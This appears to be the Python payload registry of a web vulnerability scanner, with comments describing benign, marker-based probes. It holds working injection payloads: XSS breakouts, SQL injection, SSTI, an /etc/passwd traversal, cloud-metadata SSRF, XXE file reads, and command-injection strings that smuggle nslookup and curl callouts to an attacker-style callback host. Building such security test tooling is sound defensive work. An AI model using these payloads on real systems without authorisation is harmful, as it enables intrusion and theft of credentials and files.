"""Payload registry + marker substitution for battery templates.

A template's `send` either carries an inline `payload` or a `payload_ref` into
`PAYLOADS`. Both support `{{marker}}` / `{{rand_marker}}` placeholders, replaced
at resolve time by a per-scenario unique marker (`secrets.token_hex`, supplied by
the executor). Payloads here are read-only probes; destructiveness is enforced
downstream by `payload_gate`, never by this module.
"""

from __future__ import annotations

from .schema import Send

# Keyed `<class>/<name>`. Seeded minimally; the seed library (Tasks 8-13) adds to
# this table as templates are authored.
PAYLOADS: dict[str, str] = {
    # reflects a unique marker surrounded by the dangerous chars an XSS context
    # oracle checks for survival (< > " ' /).
    "xss/reflect-unique-marker": "'\"></x{{marker}}>",
    # breaks out of a double-quoted HTML attribute into a new event-handler attr.
    "xss/attr-breakout": '"><x{{marker}}>',
    # breaks out of a single-quoted JS string literal.
    "xss/js-string-breakout": "';x{{marker}}//",
    # STORED / persistent XSS roundtrip marker. A benign injected <img> element
    # carrying the per-lead UNIQUE marker: the leading `">` breaks out of a
    # double-quoted attribute, `<img ... >` injects a real element, and the
    # marker rides in an attribute value so the stored-xss oracle can anchor a
    # tag-breakout (the whole `<img ...marker>` surviving unencoded in the VIEW
    # response) or an executable-context escape. Deliberately benign: `onerror`
    # references the undefined identifier `x{{marker}}` -- it throws, never
    # alerts, exfiltrates, or writes. No destructive content (ROE). The proof
    # is the browser-executable CONTEXT the marker lands in on readback, not
    # any server-side script execution.
    "xss/stored-marker": '"><img src=x onerror=x{{marker}}>',
    # --- sqli ---
    "sqli/error-quote": "'",
    "sqli/bool-true": "' OR '1'='1",
    "sqli/time-sleep": "' OR SLEEP(5)-- -",
    # --- ssti ---
    "ssti/polyglot": "{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}",
    "ssti/engine-jinja": "{{7*'7'}}",
    # --- lfi ---
    "lfi/etc-passwd": "../../../../../../../../etc/passwd",
    # --- open-redirect / cors / host-header ---
    "open-redirect/evil": "https://evil.example/",
    "cors/evil-origin": "https://evil.example",
    "host-header/evil": "evil-xfh.example",
    # --- ssrf (metadata target sits in the query value, not a destination) ---
    "ssrf/metadata": "http://169.254.169.254/latest/meta-data/",
    # Blind SSRF out-of-band callback: the per-lead unguessable token is the
    # LEFTMOST DNS label of the attacker-controlled callback host, so even a
    # DNS-only server-side fetch (no HTTP) still carries the token to the
    # collaborator. `{{oob_domain}}`/`{{oob_token}}` are substituted by
    # `executor._wire_oob` from the wired collaborator; with none wired they
    # stay literal and the oob oracle caps at weak (a lead), never EVIDENCE.
    # Confirmation is purely the callback -- a server that merely REFLECTS this
    # URL in its body can never mint a hit (the `oob` oracle never reads the
    # response body), so FP=0 by construction.
    "ssrf/oob-callback": "http://{{oob_token}}.{{oob_domain}}/",
    # --- command-injection / RCE -------------------------------------------
    # OOB polyglot: a single benign DNS/HTTP callout wrapped in EVERY common
    # injection context (`;` `|` `&&` `$(...)` backtick newline), Linux+Windows
    # (nslookup works on both; curl is the HTTP egress fallback). The per-lead
    # UNGUESSABLE token `{{marker}}` (minted by the executor, also set as the
    # oracle marker) is the leftmost DNS label, so a wired collaborator that
    # observes it has proof THIS lead executed code. No destructive command is
    # ever issued -- a name lookup / HTTP GET only. The `.oob` zone is a
    # placeholder the wired collaborator substitutes for its registered canary
    # zone (same deferred-infra convention as ssrf/url-param: weak until a
    # real collaborator is wired). One marker is reused across contexts so the
    # callback token is identical whichever context actually executes.
    "command-injection/oob-dns": (
        ";nslookup {{marker}}.oob;"
        "|nslookup {{marker}}.oob|"
        "&&nslookup {{marker}}.oob&&"
        "$(curl -s {{marker}}.oob)"
        "`nslookup {{marker}}.oob`"
        "\nnslookup {{marker}}.oob\n"
    ),
    # Time-based fallback for when OOB egress is blocked: a bounded `sleep 5`
    # (<= PAYLOAD_SLEEP_MAX_S, enforced by payload_gate) in the `;` context.
    # The oracle re-tests across the other contexts + a `ping -c` variant (for
    # hosts without /bin/sleep) via its confirm list; the `time` oracle judges
    # latency against a measured baseline only, never the response body.
    "command-injection/time-sleep": ";sleep 5;",
    # Webhook-style SSRF: a JSON body that drives the metadata URL into the
    # common server-side-fetch param names at once (url/callback/webhook/dest/
    # uri/target). A server honoring ANY one of them fetches IMDS; the direct-
    # response body-signature oracle (`ssrf-metadata`) then confirms on the
    # reflected metadata. Read-only intent (no destructive content), classified
    # `minimal-write` because it rides a POST.
    "ssrf/metadata-webhook-body": (
        '{"url":"http://169.254.169.254/latest/meta-data/",'
        '"callback":"http://169.254.169.254/latest/meta-data/",'
        '"webhook":"http://169.254.169.254/latest/meta-data/",'
        '"dest":"http://169.254.169.254/latest/meta-data/",'
        '"uri":"http://169.254.169.254/latest/meta-data/",'
        '"target":"http://169.254.169.254/latest/meta-data/"}'
    ),
    # --- xxe (read-only: external-entity file read + blind OOB exfil) ---------
    # Deliberately NO entity-expansion / billion-laughs payload: that is a DoS,
    # explicitly out of ROE. Each payload defines ONE external entity only.
    #
    # Classic in-band file read. The payload never contains the file's OWN
    # content (`root:x:0:` / a win.ini marker), so a server that merely
    # REFLECTS this body back can never satisfy the signature oracle -- a
    # signature hit proves the parser actually resolved the external entity
    # and read the file.
    "xxe/classic-file-read": (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        '<data>&xxe;</data>'
    ),
    # Blind / out-of-band: fetch an attacker-hosted external DTD via a
    # parameter entity. `{{oob_domain}}`/`{{oob_token}}` are substituted by
    # `executor.run` from the wired OOB collaborator (an unguessable per-lead
    # token + callback host). With no collaborator wired they stay literal and
    # the oob oracle caps at weak (a lead), never EVIDENCE.
    "xxe/oob-exfil": (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE data [<!ENTITY % ext SYSTEM '
        '"http://{{oob_domain}}/{{oob_token}}.dtd"> %ext;]>'
        '<data>probe</data>'
    ),
    # --- graphql --------------------------------------------------------------
    # Single benign introspection query. We select `types{name}` so a server
    # with introspection ENABLED reflects its own schema: the `types` list always
    # enumerates the introspection META-types (`__Schema`, `__Type`, `__TypeKind`,
    # `__Directive`, ...). The signature oracle keys on THOSE capitalized meta-type
    # names -- none of which appear in THIS query (only the LOWERCASE operational
    # tokens `__schema`/`queryType`/`types`/`name`), so a server that merely
    # ECHOES our query back can never satisfy the oracle. One read-only query, no
    # mutation, no flood.
    "graphql/introspection": (
        '{"query":"{__schema{queryType{name} types{name}}}"}'
    ),
    # Alias-batch: N aliased copies of `__typename` (a schema-free meta-field that
    # resolves on ANY GraphQL server, even with introspection disabled) in ONE
    # operation. ADVISORY-only rate-limit-bypass / query-cost-amplification
    # SIGNAL: a server with no per-operation alias/batch-cost limit resolves all N
    # aliases (every `amtbatchK` key echoed in `data`). N is BOUNDED at 10 (the
    # documented cap) -- deliberately tiny so this is a probe, never a flood/DoS
    # (ROE). The `graphql-alias-batch` oracle caps the result at `weak`.
    "graphql/alias-batch": (
        '{"query":"{'
        + " ".join(f"amtbatch{i}:__typename" for i in range(10))
        + '}"}'
    ),
}


def _substitute(text: str, marker: str) -> str:
    return text.replace("{{rand_marker}}", marker).replace("{{marker}}", marker)


def resolve(send: Send, *, marker: str) -> str:
    """Return the concrete payload for a Send, markers substituted.

    Prefers an inline `send.payload`; else looks up `send.payload_ref` in
    `PAYLOADS` (raises KeyError on an unknown ref).
    """
    if send.payload is not None:
        return _substitute(send.payload, marker)
    if send.payload_ref is None:
        raise KeyError("send has neither payload nor payload_ref")
    return _substitute(PAYLOADS[send.payload_ref], marker)
